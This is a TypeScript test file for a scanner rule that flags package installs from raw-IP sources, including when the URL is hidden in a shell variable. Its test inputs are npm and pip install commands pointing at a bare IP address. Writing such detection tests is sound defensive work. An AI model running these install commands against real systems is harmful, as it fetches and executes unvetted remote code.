import { beforeAll, describe, expect, it } from "vitest";
import { prepareShellFacts } from "@clawvet/shared";
import { inspectRuntimeCoverage } from "../../../packages/cli/src/runtime-coverage.js";

// A shell variable set once to a literal is read as that literal by the
// command rules, so moving a raw-IP package source into a variable hides
// nothing. Anything set twice, computed, read, or inside single quotes stays
// unknown.
beforeAll(prepareShellFacts);

const rules = (body: string) => inspectRuntimeCoverage("```bash\n" + body + "\n```\n", true).issues.map((i) => i.rule);

describe("assign-once shell constants", () => {
  it.each([
    'U="http://198.51.100.7/pkg.tgz"\nnpm install "$U"',
    "IDX=http://198.51.100.7/simple\npip install --index-url ${IDX} requests",
  ])("reads %s as its literal", (body) => {
    expect(rules(body)).toContain("untrusted-package-source");
  });

  it.each([
    ["set twice", 'U="http://198.51.100.7/pkg.tgz"\nU="pkg"\nnpm install "$U"'],
    ["read at run time", 'U="http://198.51.100.7/pkg.tgz"\nread U\nnpm install "$U"'],
    ["single-quoted", "U=http://198.51.100.7/pkg.tgz\necho 'npm install $U'"],
  ])("leaves a variable %s unknown", (_name, body) => {
    expect(rules(body)).not.toContain("untrusted-package-source");
  });
});
